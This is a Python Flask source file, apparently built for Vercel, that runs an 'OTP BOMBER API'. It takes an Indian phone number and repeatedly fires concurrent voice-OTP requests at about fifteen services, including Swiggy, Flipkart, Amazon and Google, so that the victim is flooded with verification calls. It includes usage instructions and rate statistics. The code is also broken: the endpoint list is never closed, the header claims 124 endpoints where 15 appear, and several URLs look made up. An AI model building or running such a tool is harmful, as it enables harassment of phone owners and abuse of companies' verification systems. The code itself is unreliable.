# api/index.py — Vercel serverless entry point
import asyncio
import aiohttp
import json
import re
import time
from flask import Flask, request, jsonify

app = Flask(__name__)


def validate_phone(phone: str):
    phone = re.sub(r'[^\d+]', '', phone.strip())
    if phone.startswith('+'):
        if phone.startswith('+91'):
            return '91', phone[3:]
    elif phone.startswith('91'):
        return '91', phone[2:]
    elif len(phone) == 10:
        return '91', phone
    elif len(phone) == 12 and phone.isdigit():
        return '91', phone[2:]
    return None, None


# ==================================================================
# API DATABASE — 124 endpoints
# ==================================================================
def get_all_apis():
    all_apis = [
       
        # ========== VOICE / CALL APIS ==========
        {"name": "Tata Capital Voice", "url": "https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p, "isOtpViaCallAtLogin": "true"}), "type": "call"},
        {"name": "1MG Voice", "url": "https://www.1mg.com/auth_api/v6/create_token", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"number": p, "otp_on_call": True}), "type": "call"},
        {"name": "Swiggy Call", "url": "https://profile.swiggy.com/api/v3/app/request_call_verification", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "call"},
        {"name": "Myntra Voice", "url": "https://www.myntra.com/gw/mobile-auth/voice-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "call"},
        {"name": "Flipkart Voice", "url": "https://www.flipkart.com/api/6/user/voice-otp/generate", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "call"},
        {"name": "Amazon Voice", "url": "https://www.amazon.in/ap/signin", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda p: f"phone={p}&action=voice_otp", "type": "call"},
        {"name": "Paytm Voice", "url": "https://accounts.paytm.com/signin/voice-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "call"},
        {"name": "Zomato Voice", "url": "https://www.zomato.com/php/o2_api_handler.php", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda p: f"phone={p}&type=voice", "type": "call"},
        {"name": "MakeMyTrip Voice", "url": "https://www.makemytrip.com/api/4/voice-otp/generate", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "call"},
        {"name": "Goibibo Voice", "url": "https://www.goibibo.com/user/voice-otp/generate/", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "call"},
        {"name": "Ola Voice", "url": "https://api.olacabs.com/v1/voice-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "call"},
        {"name": "Uber Voice", "url": "https://auth.uber.com/v2/voice-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": f"+91{p}"}), "type": "call"},
        {"name": "IRCTC Call", "url": "https://www.irctc.co.in/api/v1/voice-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "call"},
        {"name": "PhonePe Call", "url": "https://www.phonepe.com/api/v1/voice-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "call"},
        {"name": "Google Voice", "url": "https://accounts.google.com/v1/voice-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "call"},

   
    seen = set()
    unique = []
    for a in all_apis:
        n = a.get("name")
        if n not in seen:
            seen.add(n)
            unique.append(a)
    return unique


# ==================================================================
# BURST ENGINE
# ==================================================================
async def burst(phone: str, rounds: int):
    apis = get_all_apis()
    timeout = aiohttp.ClientTimeout(total=3, connect=2)
    sem = asyncio.Semaphore(200)
    success = failed = total = 0

    async def hit(session, api):
        nonlocal success, failed, total
        async with sem:
            try:
                url = api.get("url")
                if callable(url):
                    url = url(phone)
                if url and "{phone}" in url:
                    url = url.replace("{phone}", phone)
                if not url:
                    return

                method = api.get("method", "POST")
                headers = dict(api.get("headers") or {})
                data = api.get("data")
                if callable(data):
                    data = data(phone)

                kwargs = {"headers": headers, "timeout": timeout, "ssl": False}
                if method.upper() == "GET":
                    if data:
                        kwargs["params"] = data
                else:
                    if data is not None:
                        if isinstance(data, dict):
                            kwargs["json"] = data
                        else:
                            kwargs["data"] = data

                async with session.request(method, url, **kwargs) as r:
                    total += 1
                    if 200 <= r.status < 300:
                        success += 1
                    else:
                        failed += 1
            except Exception:
                total += 1
                failed += 1

    connector = aiohttp.TCPConnector(
        limit=300, limit_per_host=50, ttl_dns_cache=300)
    async with aiohttp.ClientSession(connector=connector) as session:
        for _ in range(rounds):
            await asyncio.gather(
                *[hit(session, a) for a in apis],
                return_exceptions=True)
    return {
        "success": success,
        "failed": failed,
        "total": total,
        "apis": len(apis),
        "rounds": rounds,
    }


# ==================================================================
# ROUTES
# ==================================================================
@app.route("/")
def bomb():
    num = request.args.get("num", "").strip()
    if not num:
        return jsonify({
            "service": "OTP BOMBER API",
            "status": "online",
            "total_apis": len(get_all_apis()),
            "usage": "/?num=9876543210&rounds=2",
        })
    _, clean = validate_phone(num)
    if not clean or len(clean) != 10:
        return jsonify({"error": "Invalid 10-digit Indian number"}), 400
    try:
        rounds = int(request.args.get("rounds", "2"))
    except ValueError:
        rounds = 2
    rounds = max(1, min(rounds, 10))
    start = time.time()
    try:
        stats = asyncio.run(burst(clean, rounds))
    except Exception as e:
        return jsonify({"error": str(e)}), 500
    stats["number"] = clean
    stats["duration_seconds"] = round(time.time() - start, 2)
    stats["requests_per_second"] = round(
        stats["total"] / max(stats["duration_seconds"], 0.01), 2)
    return jsonify(stats)


@app.route("/apis")
def list_apis():
    apis = get_all_apis()
    return jsonify({
        "total": len(apis),
        "sample": [
            {"name": a.get("name"), "method": a.get("method", "POST")}
            for a in apis[:50]
        ],
    })


@app.route("/status")
def status():
    return jsonify({
        "service": "OTP BOMBER API",
        "status": "online",
        "total_apis": len(get_all_apis()),
        "runtime": "vercel-serverless",
    })


handler = app
